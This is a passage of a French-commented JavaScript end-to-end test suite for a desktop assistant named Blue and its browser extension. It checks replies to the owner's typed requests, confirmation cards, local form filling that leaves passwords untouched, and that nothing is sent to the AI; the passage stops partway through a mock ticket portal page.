      ['a-essai.pdf', 'b-essai.pdf', 'a-essai (fusion).pdf', 'a-essai (pages 2 à 3).pdf', 'rapport-essai.docx', 'rapport-essai.pdf', cree].filter(Boolean).forEach(n => { try { fs.unlinkSync(f(n)); } catch (e) { } });
    }

    console.log('═══ CE QU\'IL NE FAIT PAS LUI-MÊME, DIT SIMPLEMENT');
    {
      /* le propriétaire, 14/11/2026, à l'essai du bureau : « il est quelle heure ? », « as-tu accès à mon ordinateur ? »,
         « ajoute divine dans le formulaire de reunion », « ferme teams » n'avaient pour réponse que « Je n'ai pas trouvé cela
         dans ce que je sais », et « … réunion Teams demain à 15h avec Divine » n'invitait personne, sans le dire */
      /* ses mots exacts, tels qu'il les a tapés (minuscules, sans trait d'union ni accent) */
      const avantIA = recus.length;
      await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(300);
      await dire('il est quelle heure?'); const heure = await lireFin(/nous sommes le .+\./);
      await dire('as tu accès à mon ordinateur?'); const acces = await lireFin(/./);
      await dire('Planifie une réunion Teams demain à 15h avec Divine'); const carteDivine = await lireFin(/prochaine fois|Teams/);
      /* « Ouvrir » : Teams s'ouvre, rien n'est enregistré ; la carte le dit (elle disait « Enregistré. ») */
      await confirmer(); await repFinie(/s'ouvre sur/);
      const ouvert = await page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-carte-m')].pop() || {}).textContent || '');
      /* sans IA qui voie l'écran (la clé du pilotage mise de côté) : ce qu'il ne fait pas lui-même, et ce qu'il lui faudrait */
      const cleP19 = path.join(tmp, '.blue', 'pilote.cle'), avaitP19 = fs.existsSync(cleP19) ? fs.readFileSync(cleP19) : null; if (avaitP19) fs.unlinkSync(cleP19);
      await dire('ajoute divine dans le formulaire de reunion'); const remplir = await lireFin(/Divine/);
      await dire('ferme teams'); const ferme = await lireFin(/Teams/);
      /* (02/12/2026, le propriétaire : « Blue doit être capable de faire tout ce qu'un user [fait] sous instruction ») avec une
         IA qui voit l'écran, il propose de le faire à la place de la personne : la carte du pilotage, sur ses mots ; de même
         pour ce qui ne se fait qu'à l'écran (le son, le wifi, un texte en gras) ; rien ne commence avant « Commencer » */
      fs.mkdirSync(path.dirname(cleP19), { recursive: true }); fs.writeFileSync(cleP19, avaitP19 || 'cle-pilote-essai\n');
      const carteDe19 = () => page.evaluate(() => ((document.querySelector('#blueIle .blue-log > div:last-child .blue-carte') || {}).textContent || '').replace(/\s+/g, ' '));
      const nonCarte19 = () => page.evaluate(() => { const b = document.querySelector('#blueIle .blue-log > div:last-child .blue-carte [data-non]'); if (b) b.click(); }).then(() => attendre(500));
      const tachesAvant19 = await app.evaluate(() => ((global.blueEtat.pilote || {}).taches || []).length).catch(() => 0);
      const fermeP = await dire('ferme teams'), carteFerme = await carteDe19(); await nonCarte19();
      const volume = await dire('Augmente le volume'), carteVolume = await carteDe19(); await nonCarte19();
      const gras = await dire('Peux-tu mettre le titre en gras ?'), carteGras = await carteDe19(); await nonCarte19();
      const sansSuite19 = await app.evaluate(() => ((global.blueEtat.pilote || {}).taches || []).length).catch(() => 0);
      if (!avaitP19) fs.unlinkSync(cleP19);
      chk(/^Je ne ferme pas les applications moi-même : fermez Teams de votre côté\. Pour que je le fasse à votre place, il me faut une IA qui voie l'écran\./.test(ferme)
        && /^Je prends la main sur votre écran pour cette tâche \?/.test(fermeP) && /ferme teams/.test(carteFerme) && /^Je prends la main sur votre écran pour cette tâche \?/.test(volume) && /Augmente le volume/.test(carteVolume)
        && /^Je prends la main sur votre écran pour cette tâche \?/.test(gras) && /mettre le titre en gras|Mets le titre en gras/.test(carteGras) && sansSuite19 === tachesAvant19,
        'ce qui ne se fait qu\'à l\'écran (« ferme teams », « augmente le volume », « mets le titre en gras ») : avec une IA qui voit l\'écran, il propose de le faire à la place de la personne (la carte du pilotage, sur ses mots, rien avant « Commencer ») ; sans elle, il dit ce qu\'il lui faudrait',
        { ferme: ferme.slice(0, 200), fermeP: fermeP.slice(0, 80), carteFerme: carteFerme.slice(-80), volume: volume.slice(0, 80), carteVolume: carteVolume.slice(-80), gras: gras.slice(0, 80), carteGras: carteGras.slice(-80), tachesAvant19, sansSuite19 });
      await dire('Planifie une réunion Teams demain à 16h avec paul@exemple.fr et lucie'); const carteZoe = await lireFin(/prochaine fois|Teams/);
      await page.evaluate(() => { const b = [...document.querySelectorAll('#blueIle .blue-log > div:last-child .blue-carte button')].find(x => !x.hasAttribute('data-ok')); if (b) b.click(); }); await attendre(600);
      chk(/^Il est \d{1,2} h \d\d, nous sommes le /.test(heure) && /je lis et modifie seulement les fichiers de Documents/.test(acces) && /Je ne vois votre écran que pendant une tâche/.test(acces)
        && /J'ouvre Teams sur cette réunion, déjà remplie \? Vous la vérifiez, puis vous l'envoyez\. Je n'ai pas l'adresse de Divine : ajoutez-la dans Teams, ou dites « retiens que Divine est … » pour la prochaine fois\./.test(carteDivine) && !/vérifiez les invités/.test(carteDivine)
        && ouvert === 'Ouvert.'
        && /^Je ne ferme pas les applications moi-même : fermez Teams de votre côté\./.test(ferme) && /^Je ne remplis pas Teams moi-même une fois ouvert : ajoutez Divine dans la réunion\. Pour l'inviter d'office la prochaine fois, donnez-moi son adresse : « retiens que Divine est … »\./.test(remplir)
        && /Je n'ai pas l'adresse de Lucie : ajoutez-la dans Teams/.test(carteZoe) && /Vous y vérifiez les invités/.test(carteZoe)
        && recus.length === avantIA,
        'ses mots exacts : l\'heure et le jour, sur le poste ; « as tu accès à mon ordinateur? » : ce qu\'il lit et ne lit pas ; une réunion avec une personne sans adresse le dit sur sa carte (aussi tapée en minuscules, après une adresse), et « Ouvrir » dit « Ouvert. », pas « Enregistré. » ; « ferme teams », « ajoute divine dans le formulaire » : ce qu\'il ne fait pas lui-même, et comment faire, le nom avec sa majuscule ; rien ne part vers l\'IA',
        { heure, acces: acces.slice(0, 160), carteDivine: carteDivine.slice(0, 300), ouvert, ferme, remplir, carteZoe: carteZoe.slice(0, 300) });
    }

    console.log('═══ L\'ESSAI DU 19/11/2026 : CE QUI N\'AVAIT PAS DE RÉPONSE');
    {
      /* le propriétaire, 19/11/2026, à l'essai du bureau, sans IA : « Hello » et « Bonjour » récitaient deux fois tout ce
         qu'il sait faire ; « Peux tu trouver wonda? », « quels sont les dossiers que j'au sur mon bureau? », « ecris un truc
         dedans », « ecris dans le notepad », « vas sur mon youtube cherche GTA 6 » : « Je ne sais pas encore faire cela ici » ;
         « ouvre le bloc note » : l'aide récitait la liste des applications. Ses mots exacts ; rien ne part vers l'IA */
      const avantIA = recus.length, bur = path.join(tmp, 'Bureau');
      fs.mkdirSync(path.join(bur, 'Projets'), { recursive: true }); fs.mkdirSync(path.join(bur, 'Wonda'), { recursive: true });
      fs.writeFileSync(path.join(bur, 'liste-courses.txt'), 'lait\n'); fs.writeFileSync(path.join(bur, 'Chrome.lnk'), 'x');
      fs.writeFileSync(path.join(docs, 'wonda-notes.txt'), 'rendez-vous\n'); fs.writeFileSync(path.join(docs, 'appels-essai.txt'), 'appeler Wonda lundi\n');
      await page.evaluate(() => { window.blue.nouvelle(); window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(300);
      const salut = await dire('Hello');
      let dossiers = await dire('quels sont les dossiers que j\'au sur mon bureau?'); const permettre = /Vous me le permettez/.test(dossiers);
      if (permettre) { await confirmer(); dossiers = await lireFin(/Sur votre bureau/); }
      const gestesD = await page.evaluate(() => [...[...document.querySelectorAll('#blueIle .blue-rep')].pop().querySelectorAll('.blue-go-l')].map(b => b.getAttribute('aria-label')));
      const trouve = await dire('Peux tu trouver wonda?'), rien = await dire('trouve zorglub');
      const google = await page.evaluate(() => [...[...document.querySelectorAll('#blueIle .blue-rep')].pop().querySelectorAll('.blue-go')].map(b => b.textContent));
      const lance0 = await app.evaluate(() => (global.blueEtat.lances || []).length);
      const bloc = await dire('ouvre le bloc note'); await confirmer();
      const lancees = await app.evaluate((e, n) => (global.blueEtat.lances || []).slice(n), lance0);
      const dedans = await dire('ecris un truc dedans');
      const tacheD = await page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-log > div:last-child .blue-carte .blue-carte-t, #blueIle .blue-log > div:last-child .blue-carte label')].map(x => x.textContent).join(' | ')));
      const annulerCarte = () => page.evaluate(() => { const b = [...document.querySelectorAll('#blueIle .blue-log > div:last-child .blue-carte button')].find(x => !x.hasAttribute('data-ok')); if (b) b.click(); });
      /* la carte annulée dit « D'accord. » : on l'attend avant la phrase suivante */
      const nAvant = await page.evaluate(() => document.querySelectorAll('#blueIle .blue-rep').length);
      await annulerCarte(); await page.waitForFunction(n => document.querySelectorAll('#blueIle .blue-rep').length > n && !window.blue.ile.engine.parle, nAvant, { polling: 100, timeout: 6000 }).catch(() => {}); await attendre(400);
      const notepad = await dire('ecris dans le notepad');
      const tacheN = await page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-log > div:last-child .blue-carte label')].map(x => x.textContent).join(' | ')));
      const nAvant2 = await page.evaluate(() => document.querySelectorAll('#blueIle .blue-rep').length);
      await annulerCarte(); await page.waitForFunction(n => document.querySelectorAll('#blueIle .blue-rep').length > n && !window.blue.ile.engine.parle, nAvant2, { polling: 100, timeout: 6000 }).catch(() => {}); await attendre(400);
      const sys0 = await app.evaluate(() => global.blueEtat.navigateur.systeme.length);
      const youtube = await dire('vas sur mon youtube cherche GTA 6');
      const ouverts = await app.evaluate((e, n) => global.blueEtat.navigateur.systeme.slice(n), sys0);
      /* une faute de frappe sur le poste (le propriétaire, 21/11/2026 : « que je dis ouve notepad ou bloc note ou
         bloc-note ») : le verbe et le nom à une lettre près, la carte du Bloc-notes, rien vers l'IA ; puis un nom que rien ne
         porte : avec une IA réglée, c'est elle qui essaie d'abord (« note pad », « l'éditeur de texte » peuvent être le
         Bloc-notes) ; sans IA, le corpus du bureau garde la réponse du poste */
      const fautes = await dire('ouve notpad'); const carteFautes = await page.evaluate(() => ((document.querySelector('#blueIle .blue-log > div:last-child .blue-carte') || {}).textContent || '').replace(/\s+/g, ' '));
      const nAvant3 = await page.evaluate(() => document.querySelectorAll('#blueIle .blue-rep').length);
      await annulerCarte(); await page.waitForFunction(n => document.querySelectorAll('#blueIle .blue-rep').length > n && !window.blue.ile.engine.parle, nAvant3, { polling: 100, timeout: 6000 }).catch(() => {}); await attendre(400);
      const avantW = recus.length;
      const inconnue = await dire('ouvre wonda');
      chk(/^Bonjour ! Que puis-je faire pour vous \?/.test(salut) && salut.length < 260
        && /^Sur votre bureau, \d+ dossiers et \d+ fichiers :\n• le dossier « /.test(dossiers) && /\n• le dossier « Projets »\n(?:[^\n]*\n)*?• le dossier « Wonda »\n/.test(dossiers) && /\n• Chrome \(un raccourci\)\n/.test(dossiers) && /\n• liste-courses\.txt(?:\n|$)/.test(dossiers)
        && dossiers.lastIndexOf('• le dossier') < dossiers.indexOf('• Chrome') && gestesD.includes('Ouvrir : liste-courses.txt') && !gestesD.some(g => /Chrome|\.lnk|\.exe/.test(g))
        && /^J'ai trouvé « wonda » :\n/.test(trouve) && /le dossier « Wonda », dans Bureau/.test(trouve) && /wonda-notes\.txt, dans Documents/.test(trouve) && /appels-essai\.txt, ligne 1 : « appeler Wonda lundi »/.test(trouve)
        && /^Je ne trouve « zorglub » ni dans le nom de vos fichiers et dossiers/.test(rien) && google.some(g => /^Chercher sur Google/.test(g))
        && /J'ouvre cette application/.test(bloc) && lancees.join() === 'Bloc-notes'
        && /Je prends la main sur votre écran pour cette tâche/.test(dedans) && /ecris un truc dans Bloc-notes/.test(tacheD)
        && /Je prends la main sur votre écran pour cette tâche/.test(notepad) && /ecris dans le notepad/.test(tacheN)
        && /^J'ouvre YouTube sur « GTA 6 »/.test(youtube) && ouverts.join() === 'https://www.youtube.com/results?search_query=GTA%206'
        && /J'ouvre cette application/.test(fautes) && /Bloc-notes/.test(carteFautes)
        && avantW === avantIA && recus.length === avantW + 1 && /<demande>ouvre (?:wonda|DOSSIER_\d+)<\/demande>/.test(recus[recus.length - 1] || ''),
        'ses mots exacts : « Hello », un salut court ; « quels sont les dossiers que j\'au sur mon bureau? », ses dossiers puis ses fichiers (« Ouvrir » au bout d\'un document, jamais d\'un raccourci), après la carte qui permet le bureau ; « trouve wonda », le nom des fichiers et dossiers, leur contenu ; rien de trouvé, il le dit, avec « Chercher sur Google » ; « ouvre le bloc note » au singulier ouvre Bloc-notes ; « ecris un truc dedans », puis « ecris dans le notepad » : la carte du pilotage, sur cette application ; « vas sur mon youtube cherche GTA 6 » : la recherche de YouTube ; « ouve notpad » : le Bloc-notes, à une lettre près ; rien ne part vers l\'IA, sauf « ouvre wonda », qu\'aucun nom ne porte : l\'IA réglée essaie d\'abord',
        { salut, permettre, dossiers, gestesD, trouve, rien, google, bloc, lancees, dedans: dedans.slice(0, 80), tacheD, notepad: notepad.slice(0, 80), tacheN, youtube, ouverts, fautes, carteFautes, inconnue, envois: recus.length - avantIA });
      ['Projets', 'Wonda'].forEach(d => { try { fs.rmSync(path.join(bur, d), { recursive: true, force: true }); } catch (e) { } });
      ['liste-courses.txt', 'Chrome.lnk'].forEach(n => { try { fs.unlinkSync(path.join(bur, n)); } catch (e) { } });
      ['wonda-notes.txt', 'appels-essai.txt'].forEach(n => { try { fs.unlinkSync(path.join(docs, n)); } catch (e) { } });
      /* le bureau permis par sa carte ne l'est plus pour la suite */
      reglage();
    }

    console.log('═══ L\'ESSAI DU 01/12/2026 : UNE CHAÎNE YOUTUBE, UN DOSSIER CHERCHÉ, LES ARTEFACTS');
    {
      /* le propriétaire, 01/12/2026, sans IA : « ouvre la chaîne youtube de … dans youtube sur mon navigateur chrome »,
         « je cherche le dossier S1 » (un dossier de son bureau, que Blue n'avait pas encore le droit de lire) et « tu sais
         créer les artefacts? » n'avaient que « Je ne sais pas encore faire cela ici ». Ses tournures (la chaîne porte ici un
         autre nom) ; le bureau n'est pas permis au départ (`reglage()` de la partie d'avant) ; rien ne part vers l'IA */
      const avantIA = recus.length, bur = path.join(tmp, 'Bureau');
      fs.mkdirSync(path.join(bur, 'S1'), { recursive: true });
      await page.evaluate(() => { window.blue.nouvelle(); window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(300);
      const sys0 = await app.evaluate(() => global.blueEtat.navigateur.systeme.length);
      const chaine = await dire('ouvre la chaine youtube de Cuisine Facile dans youtube sur mon navigateur chrome');
      const video = await dire('ouvre la vidéo recette du flan sur youtube');
      const ouverts = await app.evaluate((e, n) => global.blueEtat.navigateur.systeme.slice(n), sys0);
      let cherche = await dire('je cherche le dossier S1'); const carteB = /^Je ne trouve « S1 » /.test(cherche) && /Il reste votre bureau/.test(cherche) && /vous me le permettez \?/.test(cherche);
      if (carteB) { await confirmer(); cherche = await lireFin(/J'ai trouvé « S1 »/); }
      const perdu = await dire('je ne trouve pas mon fichier zorglub.txt');
      const gestesP = await page.evaluate(() => [...[...document.querySelectorAll('#blueIle .blue-rep')].pop().querySelectorAll('.blue-go')].map(b => b.textContent));
      const artefacts = await dire('tu sais créer les artefacts?');
      chk(/^J'ouvre YouTube sur les chaînes « Cuisine Facile »/.test(chaine) && /choisissez-la dans la liste/.test(chaine)
        && /^J'ouvre YouTube sur « recette du flan »/.test(video)
        && ouverts.join(' ') === 'https://www.youtube.com/results?search_query=Cuisine%20Facile&sp=EgIQAg%253D%253D https://www.youtube.com/results?search_query=recette%20du%20flan'
        && carteB && /^J'ai trouvé « S1 » : le dossier « S1 », dans Bureau\./.test(cherche)
        && /^Je ne trouve « zorglub\.txt » ni dans le nom de vos fichiers et dossiers/.test(perdu) && /ajoutez son dossier aux dossiers permis/.test(perdu)
        && gestesP.some(g => /^Ajouter un dossier permis/.test(g)) && !gestesP.some(g => /Google/.test(g))
        && /^Oui : je les appelle des vues/.test(artefacts) && /Enregistre la vue en PDF/.test(artefacts)
        && recus.length === avantIA,
        'ses tournures : « ouvre la chaine youtube de … dans youtube sur mon navigateur chrome » ouvre YouTube sur ses chaînes de ce nom, « ouvre la vidéo … sur youtube » sa recherche ; « je cherche le dossier S1 », rien ailleurs : la carte qui permet le bureau, puis le dossier trouvé ; « je ne trouve pas mon fichier … » dit comment ajouter son dossier, sans Google ; « tu sais créer les artefacts? » : ses vues ; rien vers l\'IA',
        { chaine, video, ouverts, carteB, cherche, perdu, gestesP, artefacts: artefacts.slice(0, 80), envois: recus.length - avantIA });
      try { fs.rmSync(path.join(bur, 'S1'), { recursive: true, force: true }); } catch (e) { }
      reglage();
    }

    console.log('═══ BLUE DANS LE NAVIGATEUR (L\'EXTENSION, UN VRAI CHROMIUM)');
    {
      /* le propriétaire, 14/11/2026 : « si blue peut aussi remplir de formulaire ce serait bien, naviguer sur internet
         depuis mon navigateur, scroller ». L'extension (navigateur/) chargée dans un vrai Chromium, appairée par le code
         que Blue montre ; puis, dans l'onglet actif, une page de formulaire : ses coordonnées gardées sur le poste, le
         formulaire rempli après une carte (jamais le mot de passe, dont la valeur ne vient jamais à Blue), « Annuler »,
         un champ nommé, défiler, cliquer, lire la page, aller ailleurs et revenir ; rien ne part vers l'IA */
      const avantNv = recus.length, extNv = path.join(__dirname, '..', 'navigateur');
      const pagesNv = http.createServer((rq, rs) => {
        const corps = rq.url.startsWith('/deux') ? '<!doctype html><title>Deuxième page</title><h1>Deux</h1><p>Une autre page.</p>'
          : '<!doctype html><meta charset="utf-8"><title>Inscription à l\'atelier</title><h1>Inscription</h1><h2>Vos coordonnées</h2>'
          + '<form onsubmit="event.preventDefault(); window.envoye = 1"><label for="p">Prénom</label><input id="p" name="prenom" autocomplete="given-name">'
          + '<label for="n">Nom</label><input id="n" name="nom" autocomplete="family-name"><label for="c">Adresse e-mail</label><input id="c" name="email" type="email">'
          + '<label for="t">Téléphone</label><input id="t" name="tel" type="tel"><label for="v">Ville</label><input id="v" name="ville">'
          + '<label for="u">Nom d\'utilisateur</label><input id="u" name="login"><label for="m">Mot de passe</label><input id="m" name="motdepasse" type="password" value="Secret-1234">'
          + '<label for="x">Message</label><textarea id="x" name="message"></textarea><button type="button" onclick="window.clique = (window.clique || 0) + 1">Suivant</button><button type="submit">Envoyer</button></form>'
          + '<div style="height:3000px"></div><p>Fin de la page.</p>';
        rs.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' }); rs.end(corps);
      });
      await new Promise(ok => pagesNv.listen(0, '127.0.0.1', ok));
      const urlNv = 'http://127.0.0.1:' + pagesNv.address().port + '/';
      let ctxNv = null;
      try {
        /* sans navigateur relié : il le dit ; une adresse s'ouvre par le système */
        r = await dire('Descends'); const sansLien = r;
        r = await dire('Va sur exemple.fr'); const parSysteme = (await app.evaluate(() => (global.blueEtat.navigateur || {}).systeme || [])).slice();
        ctxNv = await pw.chromium.launchPersistentContext(fs.mkdtempSync(path.join(os.tmpdir(), 'blue-chromium-')), { headless: false, args: ['--disable-extensions-except=' + extNv, '--load-extension=' + extNv, '--no-first-run'] });
        ctxNv.setDefaultTimeout(10000);
        let sw = ctxNv.serviceWorkers()[0]; if (!sw) sw = await ctxNv.waitForEvent('serviceworker', { timeout: 15000 });
        const idNv = new URL(sw.url()).host;
        /* « relie mon navigateur » : une carte à valider, et l'extension s'y relie seule, sans code (02/12/2026) ; sa fenêtre le dit.
           (L'extension y essaie son port : le réglage avancé de sa fenêtre, pour l'essai, comme un poste qui l'a changé.) */
        const fenetre = await ctxNv.newPage(); await fenetre.goto('chrome-extension://' + idNv + '/appairage.html');
        await fenetre.evaluate(p => chrome.storage.local.set({ port: p }), PORT_NAV);
        r = await dire('Relie mon navigateur'); const carteRelier = r;
        r = await confirmer(); await page.waitForFunction(() => window.bureau.navigateur.etat().then(e => e.relie), null, { timeout: 15000, polling: 200 }).catch(() => {});
        await page.waitForFunction(() => /^C'est fait : votre navigateur est relié/.test(([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || ''), null, { timeout: 12000, polling: 200 }).catch(() => {});
        const finRelier = await page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || '');
        const relie = await page.evaluate(() => window.bureau.navigateur.etat().then(e => e.relie)), codeNv = /code/i.test(finRelier) ? 'code' : 'sans code';
        await fenetre.reload(); const dit = await fenetre.waitForFunction(() => /Relié à Blue/.test(document.getElementById('etat').textContent), null, { timeout: 5000 }).then(() => true, () => false);
        await fenetre.close();
        const formNv = await ctxNv.newPage(); await formNv.goto(urlNv); await formNv.bringToFront();
        /* ses coordonnées, sur le poste ; puis le formulaire, rempli après une carte */
        r = await dire('Mes coordonnées : prénom Awa, nom Koffi, courriel awa@exemple.fr, téléphone 0612345678, ville Lomé'); await confirmer();
        const profilNv = JSON.parse(fs.readFileSync(path.join(donnees, 'profil.json'), 'utf8'));
        r = await dire('Remplis ce formulaire avec mes coordonnées'); const carteRemplir = r;
        const lignesRemplir = await page.evaluate(() => [...([...document.querySelectorAll('#blueIle .blue-carte')].pop() || document).querySelectorAll('.blue-coche')].map(x => x.textContent));
        const finRemplir = await confirmer();
        const valeurs = () => formNv.evaluate(() => ['p', 'n', 'c', 't', 'v', 'u', 'm', 'x'].map(i => document.getElementById(i).value));
        await formNv.waitForFunction(() => document.getElementById('p').value === 'Awa', null, { timeout: 5000 }).catch(() => {});
        const remplies = await valeurs();
        const annule = await cliquerAnnuler();
        await formNv.waitForFunction(() => document.getElementById('p').value === '', null, { timeout: 5000 }).catch(() => {});
        const defaites = await valeurs();
        /* un champ nommé ; un mot de passe, jamais */
        r = await dire('Mets Bonjour à tous dans le champ Message'); await confirmer();
        await formNv.waitForFunction(() => document.getElementById('x').value === 'Bonjour à tous', null, { timeout: 5000 }).catch(() => {});
        const message = (await valeurs())[7];
        r = await dire('Mets 0000 dans le champ Mot de passe'); const pasDeSecret = r;
        /* défiler, cliquer, lire, aller et revenir */
        r = await dire('Descends'); await formNv.waitForFunction(() => scrollY > 100, null, { timeout: 5000 }).catch(() => {}); const bas = await formNv.evaluate(() => scrollY);
        r = await dire('Tout en haut'); await formNv.waitForFunction(() => scrollY < 5, null, { timeout: 5000 }).catch(() => {}); const haut = await formNv.evaluate(() => scrollY);
        r = await dire('Clique sur Suivant'); const carteClic = r; await confirmer();
        const clique = await formNv.evaluate(() => window.clique || 0);
        r = await dire('Que dit cette page ?'); const lue = r;
        r = await dire('Quels champs a ce formulaire ?'); const champsDits = r;
        r = await dire('Va sur ' + urlNv + 'deux.html'); await formNv.waitForURL(/deux\.html/, { timeout: 5000 }).catch(() => {}); const ailleurs = formNv.url();
        r = await dire('Page précédente'); await formNv.waitForURL(u => !/deux\.html/.test(String(u)), { timeout: 5000 }).catch(() => {}); const revenu = formNv.url();
        const recusNv = await app.evaluate(() => ((global.blueEtat.navigateur || {}).recus || []).join('\n'));
        chk(/^Votre navigateur n'est pas encore relié à Blue\. Je relie votre navigateur à Blue \?/.test(sansLien) && parSysteme.includes('https://exemple.fr/') && /Je relie votre navigateur/.test(carteRelier) && /^C'est fait : votre navigateur est relié à Blue\./.test(finRelier) && codeNv === 'sans code' && relie && dit,
          'sans navigateur relié, « descends » propose de le relier (une carte à valider), et une adresse s\'ouvre par le système ; « relie mon navigateur » : une carte, « Relier », et l\'extension s\'y relie seule, sans code à recopier ; sa fenêtre dit « Relié à Blue »', { sansLien: sansLien.slice(0, 160), parSysteme, carteRelier: carteRelier.slice(0, 120), finRelier: finRelier.slice(0, 120), relie, dit });

        chk(profilNv.prenom === 'Awa' && profilNv.ville === 'Lomé' && lignesRemplir.length === 5 && !lignesRemplir.some(l => /Mot de passe|utilisateur/.test(l)) && /Je remplis ces 5 champs/.test(carteRemplir) && /Je n'envoie pas le formulaire/.test(carteRemplir)
          && /^C'est fait : 5 champs remplis/.test(finRemplir) && remplies.join('|') === 'Awa|Koffi|awa@exemple.fr|0612345678|Lomé||Secret-1234|' && /Annuler/.test(annule || '') && defaites.join('|') === '||||||Secret-1234|'
          && !recusNv.includes('Secret-1234'),
          'ses coordonnées gardées sur le poste ; « remplis ce formulaire avec mes coordonnées » : une carte des cinq champs (ni le mot de passe, ni le nom d\'utilisateur), puis la page remplie, son mot de passe intact et jamais lu par Blue ; « Annuler » rend les champs d\'avant', { profilNv, lignesRemplir, finRemplir, remplies, annule, defaites, secretLu: recusNv.includes('Secret-1234') });
        chk(message === 'Bonjour à tous' && /mot de passe/.test(pasDeSecret) && /tapez-le vous-même/.test(pasDeSecret) && bas > 100 && haut < 5 && /Je clique sur « Suivant » \?/.test(carteClic) && clique === 1
          && /Inscription à l'atelier/.test(lue) && /Vos coordonnées/.test(lue) && /Prénom/.test(champsDits) && /Mot de passe \(un secret/.test(champsDits) && /deux\.html$/.test(ailleurs) && !/deux\.html/.test(revenu) && recus.length === avantNv,
          'un champ nommé se remplit (après sa carte), un mot de passe jamais ; « descends » et « tout en haut » font défiler ; « clique sur Suivant » : une carte, puis le clic ; « que dit cette page ? » et « quels champs a ce formulaire ? » se lisent sur le poste ; « va sur … » et « page précédente » ; rien ne part vers l\'IA',
          { message, pasDeSecret: pasDeSecret.slice(0, 120), bas, haut, carteClic: carteClic.slice(0, 80), clique, lue: lue.slice(0, 160), champsDits: champsDits.slice(0, 300), ailleurs, revenu, envois: recus.length - avantNv });
      } catch (e) { chk(false, 'Blue dans le navigateur : ' + String(e && e.message || e).slice(0, 300)); }
      if (ctxNv) await ctxNv.close().catch(() => {});
      pagesNv.close();
    }

    console.log('═══ IL DEMANDE AU LIEU DE RESTER BLOQUÉ : UN SITE INCONNU, UNE FENÊTRE À CAPTURER, UN TICKET (02/12/2026)');
    {
      /* le propriétaire, 02/12/2026 : « s'il ne comprend pas un truc, au lieu de rester bloqué, qu'il demande à
         l'utilisateur le lien, ou de confirmer si c'est de ceci ou de cela qu'il parle », « ouvre [le portail de son entreprise] … l'adresse
         doit être dans l'historique de mon navigateur », « fais une capture d'écran de telle fenêtre d'application »,
         « crée-moi un ticket pour signaler un problème … qu'il puisse remplir les formulaires … de la plateforme accessible
         depuis mon navigateur ». Un faux portail (inventé : « Servix24 ») qui a la forme de ceux des entreprises : des
         tuiles qui ne sont pas des boutons, un formulaire qui arrive après coup, des intitulés posés à côté des champs,
         une liste déroulante faite maison, une recherche de catégorie, une zone de texte enrichi, et un bouton qui
         enregistre, que Blue ne doit jamais cliquer. Sans IA ici : rien ne peut partir. */
      const avantIA = recus.length;
      /* sans IA ici : la clé du pilotage (le faux Claude des sections d'avant) mise de côté pour la section, remise à sa
         fin ; sinon l'agent du navigateur (03/12/2026) prendrait le ticket, à la place des règles que la section vérifie */
      const cleSection = path.join(tmp, '.blue', 'pilote.cle'), cleSectionAvant = fs.existsSync(cleSection) ? fs.readFileSync(cleSection) : null;
      try { fs.unlinkSync(cleSection); } catch (e) { }
      const PORTAIL = `<!doctype html><meta charset="utf-8"><title>Servix24 Self Service Portal</title>
<style>.tuile{display:inline-block;padding:14px 18px;margin:6px;background:#d92;color:#fff} .main{cursor:pointer} .champ{margin:10px 0} .libelle{font:12px sans-serif;color:#555} .k-widget{display:inline-block;border:1px solid #999;padding:2px}
.k-select{cursor:pointer;padding:0 6px} ul{list-style:none;margin:0;padding:0;border:1px solid #999;width:260px;background:#fff} li{padding:4px 8px} .editeur{min-height:90px;border:1px solid #999;width:480px}</style>
<nav><a href="#/accueil">Accueil</a> <a href="#/tickets">Tickets</a></nav><h1>Bonjour</h1>
<div id="accueil"><div class="tuile main" id="tMat">Ticket Matériel</div><div class="tuile" ng-click="nouveau('logiciel')" id="tLog">Ticket Logiciel</div><div class="tuile main">Passer une commande</div></div>
<div id="formulaire"></div>
<script>
window.portail = { enregistre: 0, sujet: '', description: '', impact: 'Moyen', urgence: 'Moyen', categorie: '', ouvertPar: '' };
const NIVEAUX = ['Faible', 'Moyen', 'Élevé'], CATEGORIES = ['Informatique > Logiciel > Messagerie', 'Informatique > Logiciel > Bureautique', 'Informatique > Matériel > Imprimante', 'Informatique > Réseau > Wifi'];
let liste = null;
function fermer() { if (liste) { liste.remove(); liste = null; } }
function ouvrirListe(sous, valeurs, choisir) {
  fermer(); liste = document.createElement('div'); liste.className = 'k-animation-container';
  liste.innerHTML = '<ul role="listbox">' + valeurs.map(v => '<li role="option" class="k-item">' + v + '</li>').join('') + '</ul>';
  document.body.appendChild(liste); const r = sous.getBoundingClientRect(); liste.style.cssText = 'position:absolute;left:' + (r.left + scrollX) + 'px;top:' + (r.bottom + scrollY) + 'px';
  liste.addEventListener('click', e => { const li = e.target.closest('li'); if (li) { choisir(li.textContent); fermer(); } });
}
function nouveau(quoi) {
  portail.ouvertPar = quoi; portail.categorie = quoi === 'logiciel' ? 'Logiciel' : 'Matériel';
  document.getElementById('accueil').hidden = true;
  setTimeout(() => {
    document.getElementById('formulaire').innerHTML = '<h2>Ticket Nouveau</h2>'
      + '<div class="champ"><div class="libelle">Utilisateur</div><input id="util" value="Awa Koffi" readonly></div>'
      + '<div class="champ"><div class="libelle">Impact</div><span class="k-widget k-combobox"><span class="k-dropdown-wrap"><input id="impact" class="k-input" role="combobox" autocomplete="off" value="Moyen"><span class="k-select" id="impactF">▾</span></span></span></div>'
      + '<div class="champ"><div class="libelle">Urgence</div><span id="urgence" class="k-widget k-dropdown" role="listbox" tabindex="0"><span class="k-input">Moyen</span><span class="k-select">▾</span></span></div>'
      + '<div class="champ"><div class="libelle">Catégorie</div><span class="mx-picker"><input id="cat" class="recherche" autocomplete="off" value="' + portail.categorie + '"></span></div>'
      + '<div class="champ"><div class="libelle">Sujet <span class="requis">*</span></div><input id="sujet" type="text" class="saisie"></div>'
      + '<div class="champ"><div class="libelle">Description <span class="requis">*</span></div><div id="desc" class="editeur" contenteditable="true"></div></div>'
      + '<div class="champ"><div class="libelle">Pièces jointes</div><input type="file"></div>'
